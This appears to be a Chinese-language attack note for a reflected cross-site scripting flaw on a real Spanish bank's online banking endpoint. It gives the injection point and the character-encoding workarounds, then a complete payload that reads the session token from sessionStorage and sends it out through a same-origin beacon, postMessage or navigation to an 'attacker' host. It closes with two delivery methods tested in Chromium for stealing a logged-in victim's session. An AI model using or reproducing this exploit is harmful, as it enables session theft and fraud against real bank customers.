## 1. 反射模板（benign）
GET https://banca.ibercaja.es/setting/firmaevent/?token=AAA&operationid=BBB
→ 200/167B：
`<script type="text/javascript">window.parent.postMessage({event_id:'Firma',token:'AAA',operationId:'BBB', errorCode:'', errorText: '', segundoFactor: ''},'*')</script>`

注入点：token 传 `\`（%5C）逃逸引号，operationid 承载 JS。

## 2. 编码约束（关键坑）
实测响应体把传入字符实体化：`'`→`&#39;`、`"`→`&quot;`、`&`→`&amp;`、`<`→`&lt;`、`>`→`&gt;`；
反引号、圆括号、花括号、方括号、分号、竖线原样保留。
⇒ payload 内禁用 & ' " < >：字符串用反引号，别写 `&&`（用 try/catch 或三元），别写 `//` 之外的注释也可。

## 3. 可用 payload（读 sessionStorage 三令牌）
```
},location.origin);window.__pwn=1;try{window.opener.postMessage({t:sessionStorage.getItem(`0-bancadigital-spa`)},`*`)}catch(e){};new Image().src=`/__probe_dc?x=`+encodeURIComponent(btoa(sessionStorage.getItem(`0-bancadigital-spa`)||`NULL`));//
```
完整 URL：
`https://banca.ibercaja.es/setting/firmaevent/?token=%5C&operationid=` + encodeURIComponent(payload)

## 4. 外带信道（CSP img-src 只放行 *.ibercaja.es / *.ibercajadirecto.com / broker.vinea.es）
- 同源 beacon：`new Image().src='/任意路径?x='+btoa(...)` → 200（同源，允许）
- 跨源 opener.postMessage：攻击页 window 能收到 e.origin=https://banca.ibercaja.es 的消息（不受 CSP 限制）
- 顶级导航外带：`top.location=`http://attacker/leak?x=`+...` → 可行（CSP 不管导航，opener 被 noopener 剥离时也能用）
- 外部图片直连攻击域：被 CSP 拦（"violates … img-src"），别用

## 5. 投递形态（真实 Chromium 实测）
A) popup：攻击页 window.open('https://banca.ibercaja.es/','victim') 打开顶层窗 → 跨源 `window.__w.location=<payload URL>` → payload 在 banca 源执行（__pwn=1、beacon、postMessage 均命中）。注意：新开 popup 的 sessionStorage 为空，且 SPA 载入 15s 内 0 次 identidad/connect/authorize、不自发静默登录，故 popup 只能证明执行、拿不到令牌。
B) 同标签弹回（能拿真令牌）：受害者在已登录 banca 的标签页 → 同 tab 跳到攻击页（sessionStorage 按源保留，攻击源看不到）→ 攻击页 1s 后 location.replace(payload URL) 弹回 banca 源 → payload 读 sessionStorage 并外带。
⇒ 要拿会话，必须命中「受害者原本持有 banca 令牌的那个标签页」。